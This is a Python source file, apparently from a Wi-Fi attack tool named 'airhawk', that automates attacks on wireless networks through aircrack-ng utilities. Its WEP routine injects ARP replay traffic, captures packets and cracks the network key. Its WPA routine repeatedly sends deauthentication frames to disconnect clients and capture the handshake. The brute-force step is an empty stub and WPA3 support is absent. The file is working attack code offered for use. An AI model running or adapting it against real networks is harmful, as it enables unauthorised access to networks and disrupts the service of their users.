import datetime
import re
import subprocess
import threading
import time
from pathlib import Path

from airhawk.schemas import NotifyFunc


class Sniffing_protocols:
    capture: subprocess.Popen[bytes] | None = None
    arp_replay: subprocess.Popen[bytes] | None = None
    arp_deauth: subprocess.Popen[bytes] | None = None
    check_handshake: subprocess.Popen[bytes] | None = None
    aircrack: subprocess.Popen[str] | None = None

    def __init__(self, prefix: Path, notify: NotifyFunc):

        (prefix / "packets").mkdir(
            parents=True, exist_ok=True
        )  # Create folder if dont exist
        self.prefix = prefix / "packets"
        self.notify = notify

    def _get_current_time(self) -> str:
        return "_".join(str(datetime.datetime.now()).split())[:-7]

    def _find_captured_file(self, since: float):
        for _, _, files in self.prefix.walk():
            if len(files) == 0:
                return
            latest_file = self.prefix / files.pop()
            if latest_file.stat().st_mtime < since:
                return None
            return latest_file

    def _find_captured_cap_file(self, capture_prefix: str):
        pattern = Path(capture_prefix).name + "*.cap"
        caps = sorted(
            self.prefix.glob(pattern), key=lambda f: f.stat().st_mtime, reverse=True
        )
        return caps[0] if caps else None

    def _capture(self, bssid: str, channel: str, capture_prefix: str, iface: str):
        if self.capture and self.capture.poll() is None:
            self.capture.terminate()
        self.capture = subprocess.Popen(
            [
                "airodump-ng",
                "--bssid",
                bssid,
                "--channel",
                channel,
                "--write",
                capture_prefix,
                iface,
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            stdin=subprocess.DEVNULL,
        )

    def _check_handshake(self, cap: Path) -> bool:
        suffix = cap.suffix
        if suffix != ".cap":
            self.notify("Cannot find capture file", severity="error")
            return False
        try:
            result = subprocess.run(
                ["aircrack-ng", str(cap)],
                capture_output=True,
                text=True,
                timeout=15,
            )
        except subprocess.TimeoutExpired:
            return False
        return bool(re.search(r"[1-9]\d* handshake", result.stdout))

    def _brute_force(self):
        pass

    def WEP(self, iface: str, bssid: str, channel: str):
        thread = threading.Thread(
            target=self._wep_worker, args=[iface, bssid, channel], daemon=True
        )
        thread.start()

    def _wep_worker(self, iface: str, bssid: str, channel: str):
        since = time.time() - 1
        deadline = time.time() + 15
        crack_timeout = 30
        capture_prefix = str(self.prefix / ("WEP_" + self._get_current_time()))
        try:
            self._capture(bssid, channel, capture_prefix, iface)
            self.arp_replay = subprocess.Popen(
                ["aireplay-ng", "--arpreplay", "-b", bssid, iface],
                stdout=subprocess.PIPE,
            )
            assert self.arp_replay.stdout is not None
            arp_started = False
            while time.time() < deadline:
                line = self.arp_replay.stdout.readline().decode(errors="ignore")
                if "got" in line.lower() and "arp" in line.lower():
                    arp_started = True
                    break
                if self.arp_replay.poll() is not None:
                    break
                time.sleep(0.5)
            if not arp_started:
                self.notify(message="No ARP packets captured", severity="error")
                self.arp_replay.terminate()
                return

            file: Path | None = None
            while time.time() < deadline:
                file = self._find_captured_file(since)
                if file:
                    break
                time.sleep(2)
            if not file:
                self.notify(message="Cannot find capture file", severity="error")
                return
            self.aircrack = subprocess.Popen(
                ["aircrack-ng", str(file)], stdout=subprocess.PIPE, text=True
            )
            try:
                stdout, _ = self.aircrack.communicate(timeout=crack_timeout)
            except subprocess.TimeoutExpired:
                self.aircrack.terminate()
                self.notify(message="Aircrack timed out", severity="error")
                return
            if "KEY FOUND!" in stdout:
                key = stdout.split("KEY FOUND! [")[1].split("]")[0].strip()
                self.notify(message=f"Key found: {key}", severity="information")
            else:
                self.notify(message="Key not found", severity="warning")
        finally:
            self.stop()

    def WPA(self, iface: str, bssid: str, channel: str):
        thread = threading.Thread(
            target=self._wpa_worker, args=[iface, bssid, channel], daemon=True
        )
        thread.start()

    def _wpa_worker(self, iface: str, bssid: str, channel: str):
        deadline = time.time() + 60
        file: Path | None = None
        capture_prefix = str(self.prefix / ("WPA_" + self._get_current_time()))
        try:
            self._capture(bssid, channel, capture_prefix, iface)
            while time.time() < deadline:
                self.arp_deauth = subprocess.Popen(
                    ["aireplay-ng", "-D", "--deauth", "16", "-a", bssid, iface]
                )
                self.arp_deauth.wait()
                if not file:
                    file = self._find_captured_cap_file(capture_prefix)
                if file and self._check_handshake(file):
                    self.notify("Handshake is captured!")
                    break
                time.sleep(4)
            else:
                self.notify("Handshake not captured in time", severity="error")
                return
        finally:
            self.stop()
        self._brute_force()

    def WPA3(self):
        self.notify("WPA3 is not implemented yet", severity="error")

    def stop(self):
        for proc in [
            self.capture,
            self.arp_replay,
            self.arp_deauth,
            self.check_handshake,
            self.aircrack,
        ]:
            if proc and proc.poll() is None:
                proc.terminate()
